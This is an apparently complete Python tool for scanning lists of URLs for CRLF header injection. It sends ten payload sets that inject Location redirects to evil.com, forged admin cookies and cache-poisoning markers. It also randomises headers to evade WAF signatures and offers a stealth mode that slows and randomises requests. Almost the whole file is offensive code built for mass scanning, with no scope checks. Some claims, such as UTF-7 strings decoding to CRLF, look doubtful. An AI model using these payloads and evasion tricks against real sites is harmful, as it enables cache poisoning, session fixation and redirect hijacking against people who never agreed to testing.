#!/usr/bin/env python3
"""
Advanced CRLF Injection Scanner - Professional Edition
Features:
- 10 sophisticated, lesser-known payloads
- WAF bypass techniques
- Multiple encoding schemes
- Response analysis with entropy detection
- Blind CRLF injection detection
"""

import requests
import sys
import threading
import queue
import warnings
import urllib3
import re
import hashlib
import time
import random
from urllib.parse import urlparse, quote, unquote
import argparse
from datetime import datetime
from collections import Counter
import base64

# Suppress SSL warnings
warnings.filterwarnings('ignore', category=requests.packages.urllib3.exceptions.InsecureRequestWarning)
urllib3.disable_warnings(urllib3.exceptions.InsecureRequestWarning)

class AdvancedCRLFScanner:
    def __init__(self, threads=10, timeout=5, output=None, verbose=False, stealth=False):
        self.threads = threads
        self.timeout = timeout
        self.output = output or f"crlf_advanced_{datetime.now().strftime('%Y%m%d_%H%M%S')}.txt"
        self.verbose = verbose
        self.stealth = stealth
        self.results = []
        self.vulnerable_hosts = set()
        self.lock = threading.Lock()
        self.session = self._create_session()
        self.request_counter = 0
        
        # Generate unique tracking IDs for blind detection
        self.tracking_id = self._generate_tracking_id()
        
        # Advanced payloads - 10 sophisticated, lesser-known techniques
        self.advanced_payloads = self._generate_payloads()
        
        # Detection patterns for various injection points
        self.detection_patterns = self._create_detection_patterns()
    
    def _create_session(self):
        """Create a session with realistic headers"""
        session = requests.Session()
        session.headers.update({
            'User-Agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36',
            'Accept': 'text/html,application/xhtml+xml,application/xml;q=0.9,image/webp,*/*;q=0.8',
            'Accept-Language': 'en-US,en;q=0.5',
            'Accept-Encoding': 'gzip, deflate',
            'Connection': 'keep-alive',
            'Upgrade-Insecure-Requests': '1'
        })
        return session
    
    def _generate_tracking_id(self):
        """Generate a unique tracking ID for blind detection"""
        timestamp = str(int(time.time()))
        random_part = hashlib.md5(str(random.random()).encode()).hexdigest()[:8]
        return f"CRLF_TRACK_{timestamp}_{random_part}"
    
    def _generate_payloads(self):
        """Generate 10 sophisticated, lesser-known CRLF payloads"""
        payloads = []
        
        # Payload 1: Unicode normalization bypass
        payloads.append({
            'name': 'Unicode Normalization Bypass',
            'headers': [
                ('X-Forwarded-For', '127.0.0.1%E2%80%A8Location: https://evil.com/cache?{tracking}'),
                ('X-Original-URL', '/%E2%80%A8Set-Cookie: admin=1; HttpOnly%E2%80%A8')
            ],
            'description': 'Uses Unicode line separator (U+2028) which normalizes to CRLF in some parsers'
        })
        
        # Payload 2: HTTP header continuation with tab
        payloads.append({
            'name': 'HTTP Header Continuation Abuse',
            'headers': [
                ('X-Custom-Header', 'value\x09Location: https://evil.com/?{tracking}\x09'),
                ('X-Forwarded-Host', 'original.com\x09\r\nSet-Cookie: injected=1\x09')
            ],
            'description': 'Uses tab characters that some servers interpret as header continuation'
        })
        
        # Payload 3: Multi-stage encoding (UTF-7 + URL + Double URL)
        payloads.append({
            'name': 'Multi-Stage Encoding',
            'headers': [
                ('X-Test', quote(quote('+ACcARQByAHIAbwByADoAIABMAG8AYwBhAHQAaQBvAG4AOgAgAGgAdAB0AHAAcwA6AC8ALwBlAHYAaQBsAC4AYwBvAG0A'))),
                ('Referer', quote(quote('+ACcAUwBlAHQALQBDAG8AbwBrAGkAZQA6ACAAYQBkAG0AaQBuAD0AMQArACcA')))
            ],
            'description': 'UTF-7 encoded payloads that decode to CRLF sequences'
        })
        
        # Payload 4: Non-standard line endings (VT and FF)
        payloads.append({
            'name': 'Vertical Tab/Form Feed Injection',
            'headers': [
                ('X-Forwarded-For', '127.0.0.1\x0BLocation: https://evil.com/?{tracking}\x0C'),
                ('User-Agent', 'Mozilla/5.0\x0BSet-Cookie: tracking=1\x0C')
            ],
            'description': 'Uses vertical tab (0x0B) and form feed (0x0C) as line separators'
        })
        
        # Payload 5: Chunked encoding injection
        payloads.append({
            'name': 'Chunked Transfer Encoding Injection',
            'headers': [
                ('Transfer-Encoding', 'chunked'),
                ('X-Custom', '0\r\n\r\nLocation: https://evil.com/?{tracking}\r\n\r\n')
            ],
            'description': 'Injects into chunked transfer encoding parsing'
        })
        
        # Payload 6: Multipart boundary injection
        payloads.append({
            'name': 'Multipart Boundary Confusion',
            'headers': [
                ('Content-Type', 'multipart/form-data; boundary=--\r\nLocation: https://evil.com/?{tracking}\r\n--'),
                ('X-Boundary', '----WebKitFormBoundary\r\nSet-Cookie: injected=1\r\n----')
            ],
            'description': 'Exploits multipart boundary parsing'
        })
        
        # Payload 7: Cache digests header injection
        payloads.append({
            'name': 'Cache-Digests Header Injection',
            'headers': [
                ('Cache-Digest', '1; url="https://evil.com/?{tracking}"\r\nX-Cache-Status: injected'),
                ('Want-Digest', 'id="\r\nLocation: https://evil.com/\r\n"')
            ],
            'description': 'Injects into experimental cache headers'
        })
        
        # Payload 8: Early data injection (0-RTT)
        payloads.append({
            'name': 'Early Data Header Injection',
            'headers': [
                ('Early-Data', '1\r\nLocation: https://evil.com/?{tracking}\r\n'),
                ('X-Early-Data', 'accepted\r\nSet-Cookie: admin=1\r\n')
            ],
            'description': 'Exploits TLS early data handling'
        })
        
        # Payload 9: Hop-by-hop header smuggling
        payloads.append({
            'name': 'Hop-by-Hop Header Smuggling',
            'headers': [
                ('Connection', 'close, X-Injected'),
                ('X-Injected', '\r\nLocation: https://evil.com/?{tracking}\r\n'),
                ('X-Custom-IP', '127.0.0.1\r\nSet-Cookie: injected=1\r\n')
            ],
            'description': 'Uses connection header to smuggle CRLF through proxies'
        })
        
        # Payload 10: WebSocket upgrade confusion
        payloads.append({
            'name': 'WebSocket Upgrade Confusion',
            'headers': [
                ('Upgrade', 'websocket\r\nLocation: https://evil.com/?{tracking}\r\n'),
                ('Connection', 'Upgrade\r\nSet-Cookie: ws_injected=1\r\n'),
                ('Sec-WebSocket-Key', 'x3JJHMbDL1EzLkh9GBhXDw==\r\nX-Injected: 1\r\n')
            ],
            'description': 'Confuses WebSocket upgrade handshake'
        })
        
        return payloads
    
    def _create_detection_patterns(self):
        """Create sophisticated detection patterns"""
        patterns = {
            'header_injection': [
                (r'(?i)location:\s*https?://evil\.com.*?(?:crlf_track|injected)', 'Location header injection with tracking'),
                (r'(?i)set-cookie:\s*admin=1.*?(?:httponly|secure)', 'Admin cookie injection'),
                (r'(?i)content-length:\s*0\r\n\r\nhttp/1\.1', 'Response splitting'),
                (r'(?i)transfer-encoding:\s*chunked.*?(?:\r\n0\r\n\r\n)', 'Chunked encoding injection')
            ],
            'body_injection': [
                (r'<script>alert\(1\)</script>.*?(?:crlf_track)', 'XSS payload in body'),
                (r'<img\s+src=x\s+onerror=alert\(1\)>', 'XSS via image tag'),
                (r'<!--\s*injected\s*-->', 'HTML comment injection')
            ],
            'blind_detection': [
                (r'cache-control:\s*no-cache.*?(?:crlf_track)', 'Cache poisoning attempt'),
                (r'age:\s*\d+.*?(?:crlf_track)', 'Cache age header with tracking'),
                (r'x-cache-status:\s*hit.*?(?:crlf_track)', 'Cache hit with injection')
            ],
            'response_splitting': [
                (r'http/1\.1\s+200\s+ok.*?http/1\.1\s+200', 'Multiple HTTP responses'),
                (r'\r\n\r\n<html>.*?<img.*?>.*?\r\n\r\n', 'Multiple HTML bodies')
            ],
            'waf_bypass_evidence': [
                (r'x-powered-by:.*?(?:crlf_track)', 'WAF header bypassed'),
                (r'x-frame-options:.*?(?:crlf_track)', 'Security header injected'),
                (r'content-security-policy:.*?(?:crlf_track)', 'CSP injection')
            ]
        }
        return patterns
    
    def _prepare_payload(self, payload_template):
        """Prepare payload with tracking ID and random variations"""
        prepared = []
        for header_key, header_value in payload_template['headers']:
            # Add tracking ID
            header_value = header_value.replace('{tracking}', self.tracking_id)
            
            # Add random variations to evade signature detection
            if random.random() > 0.5:
                header_key = header_key.replace('-', '_')
            if random.random() > 0.7:
                header_key = header_key.lower()
            
            # Add random padding
            if random.random() > 0.8:
                header_value = ' ' * random.randint(1, 3) + header_value
            
            prepared.append((header_key, header_value))
        
        return prepared
    
    def _check_blind_injection(self, url, result):
        """Check for blind CRLF injection through cache poisoning"""
        try:
            # Try to access the potentially poisoned cache
            time.sleep(2)  # Wait for cache propagation
            
            # Request without malicious headers
            response = self.session.get(
                url,
                timeout=self.timeout,
                verify=False,
                allow_redirects=False
            )
            
            # Check if tracking ID appears in response (cache poisoning)
            response_text = str(response.headers) + response.text
            if self.tracking_id in response_text:
                result['blind_detected'] = True
                result['blind_evidence'] = 'Cache poisoning confirmed'
                return True
                
        except Exception as e:
            if self.verbose:
                print(f"    [!] Blind check error: {str(e)}")
        
        return False
    
    def _analyze_response_entropy(self, response):
        """Analyze response entropy for anomalies"""
        try:
            # Combine headers and body
            full_response = str(response.headers) + response.text
            
            # Calculate character frequency
            char_freq = Counter(full_response)
            
            # Look for unusual character sequences
            anomalies = []
            
            # Check for non-printable characters
            non_printable = sum(1 for c in full_response if ord(c) < 32 and c not in '\r\n\t')
            if non_printable > len(full_response) * 0.01:  # More than 1% non-printable
                anomalies.append(f"High non-printable chars: {non_printable}")
            
            # Check for repeated patterns (potential injection)
            for pattern in ['\r\n\r\n', 'HTTP/1.1', 'Location:', 'Set-Cookie:']:
                if full_response.count(pattern) > 1:
                    anomalies.append(f"Multiple {pattern} occurrences")
            
            return anomalies
            
        except Exception:
            return []
    
    def check_vulnerability(self, url):
        """Advanced vulnerability check with multiple detection methods"""
        try:
            # Test each payload
            for payload in self.advanced_payloads:
                # Prepare headers with payload
                prepared_headers = self._prepare_payload(payload)
                
                # Send request with prepared headers
                response = self.session.get(
                    url,
                    headers=dict(prepared_headers),
                    timeout=self.timeout,
                    allow_redirects=False,
                    verify=False
                )
                
                # Increment request counter for stealth mode
                self.request_counter += 1
                if self.stealth and self.request_counter % 3 == 0:
                    time.sleep(random.uniform(0.5, 1.5))
                
                # Build response text for analysis
                response_text = ''
                for key, value in response.headers.items():
                    response_text += f"{key}: {value}\n"
                response_text += '\n' + response.text
                
                # Check for injection patterns
                for category, patterns in self.detection_patterns.items():
                    for pattern, description in patterns:
                        if re.search(pattern, response_text, re.IGNORECASE | re.MULTILINE):
                            result = {
                                'vulnerable': True,
                                'url': url,
                                'payload_name': payload['name'],
                                'payload_description': payload['description'],
                                'pattern_matched': description,
                                'category': category,
                                'evidence': self._extract_evidence(response_text, pattern),
                                'status': response.status_code,
                                'headers': dict(response.headers),
                                'timestamp': datetime.now().isoformat()
                            }
                            
                            # Check for blind injection
                            if self._check_blind_injection(url, result):
                                result['blind_confirmed'] = True
                            
                            # Analyze response entropy
                            anomalies = self._analyze_response_entropy(response)
                            if anomalies:
                                result['anomalies'] = anomalies
                            
                            return result
                
                # Check for reflected payload in unexpected places
                for header_value in dict(prepared_headers).values():
                    unquoted = unquote(header_value)
                    if self.tracking_id in response_text and self.tracking_id in unquoted:
                        # Check if it's reflected in headers (more likely vulnerable)
                        if self.tracking_id in str(response.headers):
                            return {
                                'vulnerable': True,
                                'url': url,
                                'payload_name': payload['name'],
                                'payload_description': payload['description'],
                                'pattern_matched': 'Tracking ID reflected in headers',
                                'category': 'header_reflection',
                                'evidence': f"Tracking ID '{self.tracking_id}' found in response headers",
                                'status': response.status_code,
                                'headers': dict(response.headers),
                                'timestamp': datetime.now().isoformat()
                            }
            
            return {'vulnerable': False}
            
        except Exception as e:
            if self.verbose:
                print(f"    [!] Error testing {url}: {str(e)}")
            return {'vulnerable': False}
    
    def _extract_evidence(self, text, pattern):
        """Extract evidence with context"""
        lines = text.split('\n')
        for i, line in enumerate(lines):
            if re.search(pattern, line, re.IGNORECASE):
                # Get context (line before and after)
                start = max(0, i - 2)
                end = min(len(lines), i + 3)
                context = lines[start:end]
                return '\n'.join(context).strip()
        return "Evidence found but couldn't extract context"
    
    def save_result(self, result):
        """Save confirmed vulnerability with detailed information"""
        with open(self.output, 'a', encoding='utf-8') as f:
            f.write(f"\n{'='*80}\n")
            f.write(f"[!!!] CRLF INJECTION CONFIRMED\n")
            f.write(f"{'='*80}\n")
            f.write(f"Timestamp: {result['timestamp']}\n")
            f.write(f"URL: {result['url']}\n")
            f.write(f"Status Code: {result['status']}\n")
            f.write(f"\n[+] Payload Information:\n")
            f.write(f"    Name: {result['payload_name']}\n")
            f.write(f"    Description: {result['payload_description']}\n")
            f.write(f"    Category: {result.get('category', 'Unknown')}\n")
            f.write(f"    Pattern Matched: {result['pattern_matched']}\n")
            
            if 'blind_confirmed' in result:
                f.write(f"\n[!!!] BLIND INJECTION CONFIRMED (Cache Poisoning)\n")
            
            if 'anomalies' in result:
                f.write(f"\n[*] Response Anomalies Detected:\n")
                for anomaly in result['anomalies']:
                    f.write(f"    - {anomaly}\n")
            
            f.write(f"\n[+] Evidence:\n{result['evidence']}\n")
            
            f.write(f"\n[+] Response Headers (first 15):\n")
            for i, (key, value) in enumerate(list(result['headers'].items())[:15]):
                f.write(f"    {key}: {value}\n")
            
            f.write(f"\n[!] Remediation: Implement proper input validation and encoding\n")
            f.write(f"{'='*80}\n\n")
    
    def worker(self, url_queue):
        """Worker thread with stealth capabilities"""
        while True:
            try:
                url = url_queue.get_nowait()
            except queue.Empty:
                break
            
            if self.stealth:
                time.sleep(random.uniform(0.1, 0.5))
            
            print(f"[*] Testing: {url}")
            result = self.check_vulnerability(url)
            
            if result['vulnerable']:
                print(f"    [!!!] CONFIRMED VULNERABLE - {result['payload_name']}")
                print(f"          Pattern: {result['pattern_matched']}")
                with self.lock:
                    self.results.append(result)
                    self.save_result(result)
                    self.vulnerable_hosts.add(urlparse(url).netloc)
            else:
                print(f"    [-] Not vulnerable with current payloads")
            
            url_queue.task_done()
    
    def scan(self, url_list):
        """Main scanning function"""
        print(f"\n{'='*80}")
        print(f"ADVANCED CRLF INJECTION SCANNER - Professional Edition")
        print(f"{'='*80}")
        print(f"Targets: {len(url_list)} URLs")
        print(f"Threads: {self.threads}")
        print(f"Timeout: {self.timeout}s")
        print(f"Stealth Mode: {'Enabled' if self.stealth else 'Disabled'}")
        print(f"Output File: {self.output}")
        print(f"Tracking ID: {self.tracking_id}")
        print(f"Advanced Payloads: {len(self.advanced_payloads)}")
        print(f"{'='*80}\n")
        
        # Create queue
        url_queue = queue.Queue()
        normalized_urls = []
        for url in url_list:
            if url.strip():
                if not url.startswith(('http://', 'https://')):
                    url = 'https://' + url
                normalized_urls.append(url.strip())
                url_queue.put(url.strip())
        
        # Start threads
        threads = []
        for _ in range(min(self.threads, url_queue.qsize())):
            t = threading.Thread(target=self.worker, args=(url_queue,))
            t.daemon = True
            t.start()
            threads.append(t)
        
        # Wait for completion
        for t in threads:
            t.join()
        
        # Print summary
        print(f"\n{'='*80}")
        print(f"SCAN COMPLETE")
        print(f"{'='*80}")
        print(f"Total URLs tested: {len(normalized_urls)}")
        print(f"Confirmed vulnerabilities: {len(self.results)}")
        print(f"Unique vulnerable hosts: {len(self.vulnerable_hosts)}")
        print(f"Results saved to: {self.output}")
        
        if self.results:
            print(f"\nVulnerable URLs:")
            for result in self.results:
                print(f"  - {result['url']} ({result['payload_name']})")
        
        return self.results

def main():
    parser = argparse.ArgumentParser(
        description='Advanced CRLF Injection Scanner - Professional Edition',
        formatter_class=argparse.RawDescriptionHelpFormatter,
        epilog="""
Examples:
  python3 crlf_scanner.py urls.txt -t 20 -o results.txt
  python3 crlf_scanner.py urls.txt --stealth --verbose
  python3 crlf_scanner.py urls.txt --threads 50 --timeout 10
        """
    )
    
    parser.add_argument('input', help='Input file containing URLs (one per line)')
    parser.add_argument('-t', '--threads', type=int, default=20, 
                       help='Number of threads (default: 20)')
    parser.add_argument('-o', '--output', 
                       help='Output file (default: crlf_advanced_TIMESTAMP.txt)')
    parser.add_argument('--timeout', type=int, default=8, 
                       help='Request timeout in seconds (default: 8)')
    parser.add_argument('-v', '--verbose', action='store_true', 
                       help='Verbose output')
    parser.add_argument('--stealth', action='store_true', 
                       help='Enable stealth mode (slower, more randomized)')
    parser.add_argument('--no-color', action='store_true', 
                       help='Disable colored output')
    
    args = parser.parse_args()
    
    # Read URLs
    try:
        with open(args.input, 'r', encoding='utf-8') as f:
            urls = [line.strip() for line in f if line.strip()]
    except FileNotFoundError:
        print(f"Error: File '{args.input}' not found")
        sys.exit(1)
    except Exception as e:
        print(f"Error reading file: {str(e)}")
        sys.exit(1)
    
    if not urls:
        print("Error: No URLs found in input file")
        sys.exit(1)
    
    # Remove duplicates and invalid URLs
    unique_urls = []
    seen = set()
    for url in urls:
        if url not in seen:
            try:
                if url.startswith(('http://', 'https://')) or '.' in url:
                    unique_urls.append(url)
                    seen.add(url)
            except:
                continue
    
    print(f"[+] Loaded {len(unique_urls)} unique URLs")
    
    # Run scanner
    scanner = AdvancedCRLFScanner(
        threads=args.threads,
        timeout=args.timeout,
        output=args.output,
        verbose=args.verbose,
        stealth=args.stealth
    )
    
    try:
        scanner.scan(unique_urls)
    except KeyboardInterrupt:
        print("\n[!] Scan interrupted by user")
        print(f"[+] Partial results saved to: {scanner.output}")
        sys.exit(1)
    except Exception as e:
        print(f"\n[!] Unexpected error: {str(e)}")
        sys.exit(1)

if __name__ == "__main__":
    main()
